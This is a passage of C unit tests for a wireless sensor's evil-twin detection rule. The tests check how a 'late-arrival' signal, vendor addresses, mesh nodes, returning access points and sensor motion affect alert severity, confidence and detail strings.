    twin_radio(&s, 0,   6, 0, 0);
    twin_radio(&s, 1, 157, 0, 0);
    ASSERT_EQ(sib_of(&s), 0);
    twin_radio(&s, 1, 157, t0, 0);
    ASSERT_EQ(sib_of(&s), 0);

    /* 6 GHz is a band of its own, known only from the HE 6 GHz
     * Operation Information source: channel 1 there and channel 1 on
     * 2.4 GHz are one number and two bands. */
    twin_radio(&s, 0, 1, t0,     0);
    twin_radio(&s, 1, 1, t0 + 2, 0);
    ASSERT_EQ(sib_of(&s), 0);
    s.beacon_aps[1].channel_source = CH_SRC_HE_6GHZ;
    ASSERT_EQ(sib_of(&s), 1);
    s.beacon_aps[1].channel_source = CH_SRC_UNKNOWN;

    /* Address distance: the vehicle hotspot's complemented octets 1-2
     * are two differing bytes and inside the limit; one more is not. */
    uint8_t g24[6]  = {0x02,0x47,0x43,0x5a,0x10,0x01};
    uint8_t g5[6]   = {0x02,0xb8,0xbc,0x5a,0x10,0x01};
    uint8_t far3[6] = {0x02,0xb8,0xbc,0x5b,0x10,0x01};
    memcpy(s.beacon_aps[0].bssid, g24, 6);
    memcpy(s.beacon_aps[1].bssid, g5,  6);
    twin_radio(&s, 0,   6, t0,     0x1111u);
    twin_radio(&s, 1, 149, t0 + 2, 0x2222u);
    ASSERT_EQ(sib_of(&s), 1);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
    memcpy(s.beacon_aps[1].bssid, far3, 6);
    ASSERT_EQ(sib_of(&s), 0);
}

/* ── The copy arrives after the original (#188, ruling 3b) ────
 *
 * Masking the U/L bit left a rogue on a locally administered address
 * at WARN 35 % with a same-band vendor-IE mismatch and nothing else to
 * add. `late_arrival` is the cross-device signal the issue names for
 * it. Hand-seeded beacon rows; gaps are literals, not the constant,
 * for the reason given at test_twin_sibling_test_boundaries.
 *
 * add_beacon() stamps last_seen = now, so the earlier half has been
 * heard since the later one appeared unless a test says otherwise. */

static int late_of(const sloth_state_t *s, time_t now) {
    twin_evidence_t ev;
    twin_evidence_score(s, &s->beacon_aps[0], &s->beacon_aps[1], now, &ev);
    return ev.late_arrival;
}

/* The regression the ruling closes: an original on a vendor's address,
 * a copy on a locally administered one, one band, different vendor
 * IEs, the copy first heard ten minutes after the original.
 *
 * Before the signal existed this shape was WARN at 35 %: the two
 * assertions of test_twin_locally_administered_bssids_have_no_oui that
 * pinned it (then seeded 600 s apart) went red, CRIT and 55, when the
 * weight was added, and with the `ev.positive += TWIN_W_LATE_ARRIVAL`
 * block removed the first block here is WARN 35 again.
 *
 * Mutations (2026-11-11), each red here:
 *   - that block removed: CRIT, 55 and the marker (first block);
 *   - TWIN_W_LATE_ARRIVAL 14: CRIT (35 + 14 is under the gate), and 15
 *     stays CRIT, so the floor of the weight is pinned at 15;
 *   - the locally-administered test made `&&` (both halves): CRIT, 55
 *     and the marker, since the original here is on a vendor's address;
 *   - the `!a->first_seen || !b->first_seen` test dropped from
 *     twin_pair_late_arrival: both unset-first_seen rows (CRIT);
 *   - `late->first_seen - early->first_seen < N` made `<=`: the 120 s
 *     row; the default raised to 121: the 120 s row; lowered to 119:
 *     the 119 s row. */
static void test_twin_late_arrival_lifts_a_locally_administered_rogue(void) {
    time_t now = time(NULL);
    time_t t0  = now - 1200;
    uint8_t real[6]  = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t rogue[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", real,  "WPA2");
    add_beacon(&s, "CorpWiFi", rogue, "WPA2");
    twin_radio(&s, 0, 6, t0,       0x1111u);
    twin_radio(&s, 1, 6, t0 + 600, 0x2222u);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ(s.alerts[idx].confidence, 35 + 20);
    ASSERT(strstr(s.alerts[idx].detail,
                  "vendor-IE fingerprint differs") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, " +late-arrival") != NULL);
    /* No OUI was read to get here. */
    ASSERT(strstr(s.alerts[idx].detail, "OUI") == NULL);

    twin_evidence_t ev;
    ASSERT_EQ(twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                                  now, &ev), 1);
    ASSERT_EQ(ev.late_arrival, 1);
    ASSERT_EQ(ev.diff_oui, 0);
    ASSERT_EQ(ev.same_oui, 0);
    ASSERT_EQ(ev.hard, 0);          /* soft: a neighbour claim demotes it */
    ASSERT_EQ(ev.positive, 55);
    /* Whichever half the caller names first. */
    ASSERT_EQ(twin_evidence_score(&s, &s.beacon_aps[1], &s.beacon_aps[0],
                                  now, &ev), 1);
    ASSERT_EQ(ev.late_arrival, 1);

    /* The same two radios heard a minute apart: a sensor start, or the
     * hopper reaching the second one late. Still a pair, still under
     * the gate. */
    alerts_clear();
    twin_radio(&s, 1, 6, t0 + 60, 0x2222u);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(s.alerts[idx].confidence, 35);
    ASSERT(strstr(s.alerts[idx].detail, "late-arrival") == NULL);

    /* The edge: 120 s counts, 119 does not, whichever half was first. */
    twin_radio(&s, 1, 6, t0 + 119, 0x2222u);
    ASSERT_EQ(late_of(&s, now), 0);
    twin_radio(&s, 1, 6, t0 + 120, 0x2222u);
    ASSERT_EQ(late_of(&s, now), 1);
    twin_radio(&s, 0, 6, t0 + 120, 0x1111u);
    twin_radio(&s, 1, 6, t0,       0x2222u);
    ASSERT_EQ(late_of(&s, now), 1);
    twin_radio(&s, 0, 6, t0 + 119, 0x1111u);
    ASSERT_EQ(late_of(&s, now), 0);

    /* An unset first_seen is "cannot say", on either half: by
     * subtraction it is a gap of fifty years. */
    alerts_clear();
    twin_radio(&s, 0, 6, 0,        0x1111u);
    twin_radio(&s, 1, 6, t0 + 600, 0x2222u);
    ASSERT_EQ(late_of(&s, now), 0);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    alerts_clear();
    twin_radio(&s, 0, 6, t0, 0x1111u);
    twin_radio(&s, 1, 6, 0,  0x2222u);
    ASSERT_EQ(late_of(&s, now), 0);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);

    /* The knob moves the edge and nothing else. */
    ASSERT_EQ(tune_set_id(TUNE_TWIN_LATE_ARRIVAL_S, 300), 1);
    twin_radio(&s, 0, 6, t0,       0x1111u);
    twin_radio(&s, 1, 6, t0 + 299, 0x2222u);
    ASSERT_EQ(late_of(&s, now), 0);
    twin_radio(&s, 1, 6, t0 + 300, 0x2222u);
    ASSERT_EQ(late_of(&s, now), 1);
    tune_reset();
    twin_radio(&s, 1, 6, t0 + 299, 0x2222u);
    ASSERT_EQ(late_of(&s, now), 1);
}

/* Legitimate late arrivals: a mesh node powered on an hour after the
 * first, the same vendor, the same band, different vendor IEs (another
 * model). It is the 20 % WARN it was before the signal existed, inside
 * slothweb's 20 % mute, with no marker: the late arrival is for a pair
 * with a locally administered half (owner ruling on review; this block
 * pinned 40 % and the marker before it). So is a two-vendor pair with
 * nothing but its OUIs, heard an hour apart: 20 %.
 *
 * And a late arrival is not evidence on its own. A guest network's
 * locally administered BSSID with nothing else to show is no row at
 * all, as it was before: the signal corroborates a pair and never
 * nominates one.
 *
 * Mutations (2026-11-11): the locally-administered test dropped from
 * the late-arrival block in twin_evidence_score (the first block read
 * 40 % with the marker, the OUI-only block 40 %); the `ev.positive > 0
 * &&` guard dropped (the last block raised a WARN at 20 %). */
static void test_twin_late_arrival_does_not_lift_a_same_vendor_mesh(void) {
    time_t now = time(NULL);
    uint8_t node1[6] = {0xe8,0x9c,0x25,0x10,0x20,0x30};
    uint8_t node2[6] = {0xe8,0x9c,0x25,0x77,0x41,0x9c};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "HomeMesh", node1, "WPA2");
    add_beacon(&s, "HomeMesh", node2, "WPA2");
    twin_radio(&s, 0, 11, now - 7200, 0x1111u);
    twin_radio(&s, 1, 11, now - 3600, 0x2222u);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(s.alerts[idx].confidence, 35 - 15);
    ASSERT(strstr(s.alerts[idx].detail, "late-arrival") == NULL);
    ASSERT(strstr(s.alerts[idx].detail, " +same-vendor-OUI") != NULL);
    twin_evidence_t ev;
    ASSERT_EQ(twin_evidence_score(&s, &s.beacon_aps[0], &s.beacon_aps[1],
                                  now, &ev), 1);
    ASSERT_EQ(ev.late_arrival, 0);

    /* Two vendors, the same vendor IEs, an hour apart: the OUI-only
     * row, at the 20 % it has always been. */
    alerts_clear();
    uint8_t other[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    memcpy(s.beacon_aps[1].bssid, other, 6);
    twin_radio(&s, 1, 11, now - 3600, 0x1111u);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(s.alerts[idx].confidence, 20);
    ASSERT(strstr(s.alerts[idx].detail, "late-arrival") == NULL);

    /* Nor where there is no OUI to deduct: a guest network's locally
     * administered BSSID on a second node, an hour later, on another
     * band. It was silent before the signal and it is silent now. */
    alerts_clear();
    uint8_t guest[6] = {0xea,0x9c,0x25,0x77,0x41,0x9d};
    memcpy(s.beacon_aps[1].bssid, guest, 6);
    twin_radio(&s, 1, 36, now - 3600, 0x2222u);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
    ASSERT_EQ(late_of(&s, now), 0);
}

/* "Later" has to mean both were on the air at once. The table forgets
 * an AP BEACON_AGE_SECS (300) after it was last heard, so a sensor
 * driven past two APs of one carrier SSID a few minutes apart holds
 * both with a gap of minutes, and the first was never heard again.
 * The earlier half must have been heard at or after the later half's
 * first_seen.
 *
 * Mutations (2026-11-11): the `early->last_seen < late->first_seen`
 * test dropped (the first and last rows read 1); made `<=` (the "same
 * second" row read 0). */
static void test_twin_late_arrival_needs_both_on_the_air(void) {
    time_t now = time(NULL);
    time_t t0  = now - 1200;
    uint8_t real[6]  = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t rogue[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", real,  "WPA2");
    add_beacon(&s, "CorpWiFi", rogue, "WPA2");
    twin_radio(&s, 0, 6, t0,       0x1111u);
    twin_radio(&s, 1, 6, t0 + 600, 0x2222u);

    s.beacon_aps[0].last_seen = t0 + 599;       /* gone before the copy */
    ASSERT_EQ(late_of(&s, now), 0);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(s.alerts[idx].confidence, 35);

    s.beacon_aps[0].last_seen = t0 + 600;       /* the same second */
    ASSERT_EQ(late_of(&s, now), 1);

    /* The later half's own last_seen is not the question, and neither
     * is which slot holds the earlier one. */
    twin_radio(&s, 0, 6, t0 + 600, 0x1111u);
    twin_radio(&s, 1, 6, t0,       0x2222u);
    s.beacon_aps[0].last_seen = now;
    s.beacon_aps[1].last_seen = t0 + 599;
    ASSERT_EQ(late_of(&s, now), 0);
}

/* A moving sensor hears things in the order of its route. The later
 * half must have been first heard at least the wait after the sensor
 * was last known to be moving, and that has to be remembered: the
 * fix history is a minute deep and the pair's gap stands for hours.
 *
 * The decision, stated: a late arrival heard while the sensor moves
 * does not count, and neither does one heard in the wait after it
 * stops (parking is a sensor start). No GNSS, or no speed in the fix,
 * is "not known to be moving" and suppresses nothing, as in #189.
 *
 * `now` is passed to the scorer by hand so the sensor can stop, wait
 * and listen without the test sleeping.
 *
 * Mutations (2026-11-11), each red here:
 *   - the `g_twin_moved_at &&` clause dropped from
 *     twin_pair_late_arrival: the "while it moves" and "after it
 *     parked" rows read 1;
 *   - the memory replaced by a look at the current fix
 *     (twin_note_motion() assigning 0 when the sensor is not moving):
 *     the "after it parked" rows;
 *   - its comparison made `<=`: the +120 s row; the wait read as 121:
 *     the +120 s row; as 119: the +119 s row;
 *   - twin_note_motion() removed from rule_evil_twin: the "drive with
 *     no pair in earshot" row;
 *   - rules_twin_forget() removed from alerts_clear(): the row after
 *     "Clearing the engine". */
static void test_twin_late_arrival_is_not_read_off_a_moving_sensor(void) {
    time_t T = time(NULL);
    uint8_t real[6]  = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t rogue[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};
    static gnss_hist_t h;

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", real,  "WPA2");
    add_beacon(&s, "CorpWiFi", rogue, "WPA2");
    twin_radio(&s, 0, 6, T - 1200, 0x1111u);
    twin_radio(&s, 1, 6, T - 600,  0x2222u);
    s.beacon_aps[0].last_seen = T + 100000;     /* heard throughout */
    s.gnss_hist = &h;

    memset(&h, 0, sizeof(h));                   /* GNSS, but no fix yet */
    ASSERT_EQ(late_of(&s, T), 1);

    prox_gnss_fix(&h, T - 5, 0, 12.0);          /* a fix with no speed */
    ASSERT_EQ(late_of(&s, T), 1);
    prox_gnss_fix(&h, T - 5, 1, 0.3);           /* parked, jitter */
    ASSERT_EQ(late_of(&s, T), 1);

    prox_gnss_fix(&h, T - 5, 1, 12.0);          /* while it moves */
    ASSERT_EQ(late_of(&s, T), 0);

    /* After it parked: ten minutes on, the moving fix long out of the
     * window, and the gap it drove through is still not evidence. */
    ASSERT_EQ(late_of(&s, T + 600), 0);
    memset(&h, 0, sizeof(h));
    ASSERT_EQ(late_of(&s, T + 600), 0);

    /* A copy that turns up once the sensor has stood still for the
     * wait counts; a second sooner does not. */
    twin_radio(&s, 1, 6, T + 119, 0x2222u);
    ASSERT_EQ(late_of(&s, T + 600), 0);
    twin_radio(&s, 1, 6, T + 120, 0x2222u);
    ASSERT_EQ(late_of(&s, T + 600), 1);

    /* Clearing the engine forgets the drive with the rest of the rule
     * history. */
    twin_radio(&s, 1, 6, T - 600, 0x2222u);
    ASSERT_EQ(late_of(&s, T + 600), 0);
    alerts_clear();
    ASSERT_EQ(late_of(&s, T + 600), 1);

    /* A drive with no pair in earshot is still a drive: the rule notes
     * it every tick, not only when the scorer has a pair to score. */
    alerts_clear();
    static sloth_state_t empty; seed_state(&empty);
    prox_gnss_fix(&h, T - 5, 1, 12.0);
    empty.gnss_hist = &h;
    alerts_update(&empty);
    memset(&h, 0, sizeof(h));
    ASSERT_EQ(late_of(&s, T + 600), 0);

    alerts_clear();
    ASSERT_EQ(late_of(&s, T + 600), 1);
}

/* An AP that drops out and comes back is not a late arrival (#188,
 * owner ruling on the reviewer's finding). The table rebuilds an entry
 * it dropped under a new first_seen, so the later half must carry a
 * name new to the session on its address (beacon_ap_t.arrival, stamped
 * by the table: tests/test_beacon_snoop.c, test_recall_*). A return
 * does not count, and neither does an entry the table's memory can no
 * longer vouch for. The earlier half's stamp is not the question: a
 * re-insert there only shortens the gap.
 *
 * Mutations (2026-11-11), each red here: the arrival clause dropped
 * from twin_pair_late_arrival (the three 0 rows, and the alert went
 * CRIT at 55); `!= BEACON_ARRIVAL_NEW` made `== BEACON_ARRIVAL_RETURN`
 * (the UNSURE row); the clause reading the earlier half's stamp
 * instead (every row after the first). */
static void test_twin_late_arrival_needs_a_name_new_to_the_session(void) {
    time_t now = time(NULL);
    time_t t0  = now - 1200;
    uint8_t real[6]  = {0x00,0x11,0x22,0x33,0x44,0x55};
    uint8_t rogue[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", real,  "WPA2");
    add_beacon(&s, "CorpWiFi", rogue, "WPA2");
    twin_radio(&s, 0, 6, t0,       0x1111u);
    twin_radio(&s, 1, 6, t0 + 600, 0x2222u);
    ASSERT_EQ(late_of(&s, now), 1);             /* never heard before */

    s.beacon_aps[1].arrival = BEACON_ARRIVAL_RETURN;
    ASSERT_EQ(late_of(&s, now), 0);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_EQ(s.alerts[idx].confidence, 35);
    ASSERT(strstr(s.alerts[idx].detail, "late-arrival") == NULL);

    s.beacon_aps[1].arrival = BEACON_ARRIVAL_UNSURE;
    ASSERT_EQ(late_of(&s, now), 0);

    /* Whichever slot holds the later half. */
    twin_radio(&s, 0, 6, t0 + 600, 0x1111u);
    twin_radio(&s, 1, 6, t0,       0x2222u);
    s.beacon_aps[1].last_seen = now;
    s.beacon_aps[1].arrival   = BEACON_ARRIVAL_NEW;
    s.beacon_aps[0].arrival   = BEACON_ARRIVAL_RETURN;
    ASSERT_EQ(late_of(&s, now), 0);

    /* The earlier half having come back is not the question. */
    s.beacon_aps[0].arrival = BEACON_ARRIVAL_NEW;
    s.beacon_aps[1].arrival = BEACON_ARRIVAL_RETURN;
    ASSERT_EQ(late_of(&s, now), 1);
}

/* The field shape, end to end through the real table: two routers,
 * one on a vendor's address and one on a locally administered one, one
 * band, different vendor IEs. The second falls silent for longer than
 * the table keeps an entry and comes back ten minutes after the first
 * was first heard. It was CRIT at 55 % on that; it is the WARN at 35 %
 * it was before the signal existed.
 *
 * And the true positive beside it: the same original, and a BSSID the
 * session has never heard, appearing at the same moment. CRIT, 55.
 *
 * The issue's pair was under a carrier SSID ("Spectrum Mobile"). Since
 * 2026-11-12 that name is context of its own and would decide both
 * blocks (test_twin_carrier_ssid_is_context), so this test, which is
 * about the arrival stamp, uses a name of no carrier's. The copy is
 * heard on the beacons a soft CRIT needs (`twin.crit_min_beacons`); on
 * one it is `faint`.
 *
 * The clocks are stubbed so the table can age without the test
 * sleeping. Channel and vendor-IE hash are set on the snapshot, as
 * every twin test here does: what is under test is first_seen,
 * last_seen and the arrival stamp, which the table wrote.
 *
 * Mutation (2026-11-11): recall_note_dropped() removed from the
 * age-out in beacon_snapshot(); the first block went CRIT at 55 with
 * the marker. */
static time_t   g_tw_wall;
static uint64_t g_tw_mono;
static time_t   tw_wall(void) { return g_tw_wall; }
static uint64_t tw_mono(void) { return g_tw_mono; }
static void tw_tick(int secs) {
    g_tw_wall += secs;
    g_tw_mono += (uint64_t)secs * 1000u;
}
static int tw_slot(const sloth_state_t *s, const uint8_t bssid[6]) {
    for (int i = 0; i < s->beacon_count; i++)
        if (memcmp(s->beacon_aps[i].bssid, bssid, 6) == 0) return i;
    return -1;
}

static void test_twin_an_ap_that_returns_is_not_a_late_arrival(void) {
    uint8_t r1[6]    = {0x80,0xd0,0x4a,0x10,0x20,0x30};
    uint8_t r2[6]    = {0xe2,0xdb,0xd1,0x40,0x50,0x60};
    uint8_t rogue[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};
    static sloth_state_t s;

    for (int pass = 0; pass < 2; pass++) {
        const uint8_t *second = pass == 0 ? r2 : rogue;
        alerts_clear(); beacon_clear();
        sloth_clock_test_set(tw_mono, tw_wall);
        g_tw_wall = 1700000000;
        g_tw_mono = 5000000;

        beacon_record(r1, "Riverside", -60, 6, "WPA2", 100, NULL);
        if (pass == 0) {
            tw_tick(5);
            beacon_record(r2, "Riverside", -88, 6, "WPA2", 100, NULL);
        }
        /* The first router is heard throughout; the second is not. */
        for (int k = 0; k < 6; k++) {
            tw_tick(100);
            /* Two frames a step: a steadily heard original, 50 s a
             * frame, inside TWIN_STEADY_FRAME_S (#227). */
            for (int f = 0; f < 2; f++)
                beacon_record(r1, "Riverside", -60, 6, "WPA2", 100, NULL);
            seed_state(&s);
            beacon_snapshot(&s);
        }
        ASSERT_EQ(s.beacon_count, 1);           /* r2 aged out, if it was there */

        for (int k = 0; k < TWIN_CRIT_MIN_BEACONS_DEFAULT; k++)
            beacon_record(second, "Riverside", -88, 6, "WPA2", 100, NULL);
        tw_tick(1);
        beacon_record(r1, "Riverside", -60, 6, "WPA2", 100, NULL);
        seed_state(&s);
        beacon_snapshot(&s);
        ASSERT_EQ(s.beacon_count, 2);
        int i1 = tw_slot(&s, r1), i2 = tw_slot(&s, second);
        ASSERT(i1 >= 0 && i2 >= 0);
        if (i1 < 0 || i2 < 0) break;
        s.beacon_aps[i1].fp.vendor_ies_hash = 0x1111u;
        s.beacon_aps[i2].fp.vendor_ies_hash = 0x2222u;
        /* Ten minutes after the first was first heard. */
        ASSERT_EQ((long long)(s.beacon_aps[i2].first_seen -
                              s.beacon_aps[i1].first_seen),
                  pass == 0 ? 605 : 600);

        alerts_update(&s);
        int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
        ASSERT(idx >= 0);
        if (idx < 0) break;
        if (pass == 0) {
            ASSERT_EQ((int)s.beacon_aps[i2].arrival, BEACON_ARRIVAL_RETURN);
            ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
            ASSERT_EQ(s.alerts[idx].confidence, 35);
            ASSERT(strstr(s.alerts[idx].detail, "late-arrival") == NULL);
        } else {
            ASSERT_EQ((int)s.beacon_aps[i2].arrival, BEACON_ARRIVAL_NEW);
            ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
            ASSERT_EQ(s.alerts[idx].confidence, 55);
            ASSERT(strstr(s.alerts[idx].detail, " +late-arrival") != NULL);
        }
    }
    sloth_clock_test_set(NULL, NULL);
    alerts_clear(); beacon_clear();
}

/* The longest details the same-security branch writes: a 16-octet
 * SSID and every phrase that can stand together (inventory mismatch,
 * neighbour claim, a steer, the class note, and either the same-OUI
 * note or the late arrival). The two exclude each other since the late
 * arrival was restricted to a pair with a locally administered half:
 * same-OUI needs two globally administered addresses. Each has to
 * arrive whole, since the class note is last and is what a cut would
 * take. 264 with the same-OUI note and 261 with the late arrival;
 * `wired=yes` in place of `wired=?` is two more, and ALERT_DETAIL_LEN
 * is 320.
 *
 * The evidence note is 63 characters at its longest now and would fit
 * the 64 bytes it had before " +late-arrival"; it is left at 80, and
 * the mutation this test once named (note[80] put back to 64) no
 * longer turns anything red. With note[60] both blocks lost the end
 * of "(unverified)" and went red. */
static void test_twin_detail_fits_with_every_phrase(void) {
    static const char *INV_LONG =
        "{\"version\":\"2026-09-25.1\",\"site\":\"hq-3f\","
        "\"networks\":[{\"ssid\":\"SixteenOctetSSID\","
        "\"security_profile\":\"wpa2-enterprise\","
        "\"bssids\":[\"a8:bb:cc:00:11:22\"]}]}";
    time_t t0 = time(NULL) - 1200;
    uint8_t ok[6]      = {0xa8,0xbb,0xcc,0x00,0x11,0x22};
    uint8_t bad[6]     = {0xa8,0xbb,0xcc,0x77,0x41,0x9c};
    uint8_t steerer[6] = {0x5c,0x11,0x22,0x33,0x44,0x55};

    ASSERT_EQ(use_inventory(INV_LONG), 1);
    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "SixteenOctetSSID", ok,  "WPA2");
    add_beacon(&s, "SixteenOctetSSID", bad, "WPA2");
    twin_radio(&s, 0, 6, t0,       0x1111u);
    twin_radio(&s, 1, 6, t0 + 600, 0x2222u);
    add_neighbor(&s, ok, bad);
    seed_steer(&s, steerer, bad, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        const char *d = s.alerts[idx].detail;
        size_t n = strlen(d);
        ASSERT_EQ((long long)n, 264);
        ASSERT(n + 2 < ALERT_DETAIL_LEN);
        ASSERT(strstr(d, "'SixteenOctetSSID' on ") == d);
        ASSERT(strstr(d, " - BSSID not in the approved inventory"
                         " +not in inventory +same-vendor-OUI"
                         " +802.11k claim (unverified)"
                         " +btm-steered by 5c:11:22:33:44:55") != NULL);
        ASSERT(n >= 25 &&
               strcmp(d + n - 25, " [class=impostor wired=?]") == 0);
    }

    /* The same row with the unapproved half on a locally administered
     * address: no OUI note, and the late arrival in its place. */
    alerts_clear();
    uint8_t local[6] = {0x02,0x9a,0x3c,0x71,0x5e,0x08};
    static sloth_state_t u; seed_state(&u);
    add_beacon(&u, "SixteenOctetSSID", ok,    "WPA2");
    add_beacon(&u, "SixteenOctetSSID", local, "WPA2");
    twin_radio(&u, 0, 6, t0,       0x1111u);
    twin_radio(&u, 1, 6, t0 + 600, 0x2222u);
    add_neighbor(&u, ok, local);
    seed_steer(&u, steerer, local, 1);
    alerts_update(&u);
    idx = find_alert(&u, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        const char *d = u.alerts[idx].detail;
        size_t n = strlen(d);
        ASSERT_EQ((long long)n, 261);
        ASSERT(strstr(d, " - BSSID not in the approved inventory"
                         " +not in inventory +late-arrival"
                         " +802.11k claim (unverified)"
                         " +btm-steered by 5c:11:22:33:44:55") != NULL);
        ASSERT(n >= 25 &&
               strcmp(d + n - 25, " [class=impostor wired=?]") == 0);
    }
    no_inventory();

    /* The first row again under a carrier SSID, with the unapproved half
     * barely heard (2026-11-12): both notes besides every other. A
     * carrier name is at most 15 octets, so this is the longest detail
     * that can occur, 284; a 16-octet name could not carry the carrier
     * note, and the 285 that rules_twin.c allows for is that bound. */
    static const char *INV_CARRIER =
        "{\"version\":\"2026-09-25.1\",\"site\":\"hq-3f\","
        "\"networks\":[{\"ssid\":\"Spectrum Mobile\","
        "\"security_profile\":\"wpa2-enterprise\","
        "\"bssids\":[\"a8:bb:cc:00:11:22\"]}]}";
    ASSERT_EQ(use_inventory(INV_CARRIER), 1);
    alerts_clear();
    static sloth_state_t w; seed_state(&w);
    add_beacon(&w, "Spectrum Mobile", ok,  "WPA2");
    add_beacon(&w, "Spectrum Mobile", bad, "WPA2");
    twin_radio(&w, 0, 6, t0,       0x1111u);
    twin_radio(&w, 1, 6, t0 + 600, 0x2222u);
    w.beacon_aps[1].signal_dbm = -100;
    add_neighbor(&w, ok, bad);
    seed_steer(&w, steerer, bad, 1);
    alerts_update(&w);
    idx = find_alert(&w, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        const char *d = w.alerts[idx].detail;
        size_t n = strlen(d);
        ASSERT_EQ((long long)n, 284);
        ASSERT_EQ((int)w.alerts[idx].sev, (int)ALERT_SEV_CRIT);   /* hard */
        ASSERT(strstr(d, " - BSSID not in the approved inventory"
                         " +not in inventory +same-vendor-OUI"
                         " +carrier SSID +faint"
                         " +802.11k claim (unverified)"
                         " +btm-steered by 5c:11:22:33:44:55") != NULL);
        ASSERT(n >= 25 &&
               strcmp(d + n - 25, " [class=impostor wired=?]") == 0);
    }
    no_inventory();

    /* And as two mesh nodes' guest VAPs (#227): both halves locally
     * administered, so no same-OUI note, the late arrival and the mesh
     * note in its place, 7 longer: 291 under a 15-octet carrier name,
     * and the 292 rules_twin.c allows for under a 16-octet one. */
    static const char *INV_MESH =
        "{\"version\":\"2026-09-25.1\",\"site\":\"hq-3f\","
        "\"networks\":[{\"ssid\":\"Spectrum Mobile\","
        "\"security_profile\":\"wpa2-enterprise\","
        "\"bssids\":[\"aa:bb:cc:00:11:22\"]}]}";
    uint8_t g_ok[6]  = {0xaa,0xbb,0xcc,0x00,0x11,0x22};
    uint8_t g_bad[6] = {0xaa,0xbb,0xcc,0x00,0x41,0x9c};
    uint8_t m_ok[6]  = {0xa8,0xbb,0xcc,0x00,0x11,0x22};
    uint8_t m_bad[6] = {0xa8,0xbb,0xcc,0x00,0x41,0x9c};
    ASSERT_EQ(use_inventory(INV_MESH), 1);
    alerts_clear();
    static sloth_state_t m; seed_state(&m);
    add_beacon(&m, "Spectrum Mobile", g_ok,  "WPA2");
    add_beacon(&m, "Spectrum Mobile", g_bad, "WPA2");
    add_beacon(&m, "Mesh-Main", m_ok,  "WPA2");
    add_beacon(&m, "Mesh-Main", m_bad, "WPA2");
    twin_radio(&m, 0, 6, t0,       0x1111u);
    twin_radio(&m, 1, 6, t0 + 600, 0x2222u);
    m.beacon_aps[1].signal_dbm = -100;
    add_neighbor(&m, g_ok, g_bad);
    seed_steer(&m, steerer, g_bad, 1);
    alerts_update(&m);
    idx = find_alert(&m, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        const char *d = m.alerts[idx].detail;
        size_t n = strlen(d);
        ASSERT_EQ((long long)n, 291);
        ASSERT(n + 2 < ALERT_DETAIL_LEN);
        ASSERT_EQ((int)m.alerts[idx].sev, (int)ALERT_SEV_CRIT);   /* hard */
        ASSERT(strstr(d, " - BSSID not in the approved inventory"
                         " +not in inventory +late-arrival"
                         " +carrier SSID +mesh VAP +faint"
                         " +802.11k claim (unverified)"
                         " +btm-steered by 5c:11:22:33:44:55") != NULL);
        ASSERT(n >= 25 &&
               strcmp(d + n - 25, " [class=impostor wired=?]") == 0);
    }
